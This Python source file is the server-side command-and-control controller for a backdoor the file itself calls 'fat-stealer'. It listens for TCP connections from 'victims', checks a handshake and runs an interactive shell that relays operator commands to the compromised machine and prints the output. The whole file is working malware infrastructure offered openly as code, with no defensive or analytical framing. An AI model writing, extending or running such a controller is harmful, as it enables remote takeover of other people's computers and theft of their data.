"""Server-side controller for the fat-stealer backdoor.

Accepts TCP connections from victims and provides an interactive
command shell to send commands to the victim machine.
"""

from __future__ import annotations

import socket

from malware.config import load_config
from malware.framing import recv_frame, send_frame

BACKLOG = 1


def resolve_endpoint() -> tuple[str, int]:
    """Read the C2 endpoint from config.json (defaults if missing)."""
    config = load_config()
    return config.backdoor_host, config.backdoor_port


def accept_connections() -> None:
    """Bind the C2 socket and serve victims until Ctrl+C."""
    host, port = resolve_endpoint()

    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

    try:
        server.bind((host, port))
        server.listen(BACKLOG)
        print(f"\n[+] fat-stealer server running on {host}:{port}")
        print("[+] Waiting for victim to connect...")

        while True:
            print("\nWaiting for incoming connection...")
            client, addr = server.accept()
            try:
                handle_client(client, addr)
            except OSError:
                print("[-] Connection error; back to listening.")
            finally:
                client.close()

    except KeyboardInterrupt:
        print("\n[!] Server shutting down.")
    finally:
        server.close()


def handle_client(client: socket.socket, addr: tuple) -> None:
    """Run the handshake and then the command session for one victim."""
    print(f"\n[+] Connection established from: {format_connection_info(addr)}")
    try:
        handshake = recv_frame(client).decode("utf-8").strip()
    except ConnectionError:
        print("[-] Client disconnected during handshake.")
        return

    if handshake == "1":
        start_command_session(client)
    else:
        print("[-] Invalid handshake.")


def start_command_session(client: socket.socket) -> None:
    """Relay operator commands to the victim until either side hangs up."""
    while True:
        try:
            command = input("\nJet@cmd >>  ").strip()

            if not command:
                continue

            send_frame(client, command.encode("utf-8"))
            response = recv_frame(client)
            print(response.decode("utf-8", errors="replace"))

        except KeyboardInterrupt:
            print("\n[!] Disconnecting client.")
            break

        except (ConnectionError, OSError, EOFError):
            print("[-] Client disconnected.")
            break


def format_connection_info(addr: tuple) -> str:
    """Format an (ip, port) tuple for display."""
    ip, port = addr
    return f"{ip}:{port}"


if __name__ == "__main__":
    accept_connections()
